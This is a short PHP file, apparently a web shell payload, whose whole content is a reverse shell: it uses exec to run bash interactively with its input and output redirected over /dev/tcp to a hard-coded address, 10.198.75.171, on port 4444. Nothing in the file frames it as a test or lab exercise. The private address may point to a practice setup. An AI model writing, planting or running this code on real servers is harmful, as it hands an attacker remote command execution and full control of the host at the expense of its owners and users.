<?php
$ip = "10.198.75.171";
$port = 4444;
exec("/bin/bash -c 'bash -i >& /dev/tcp/$ip/$port 0>&1'");
?>


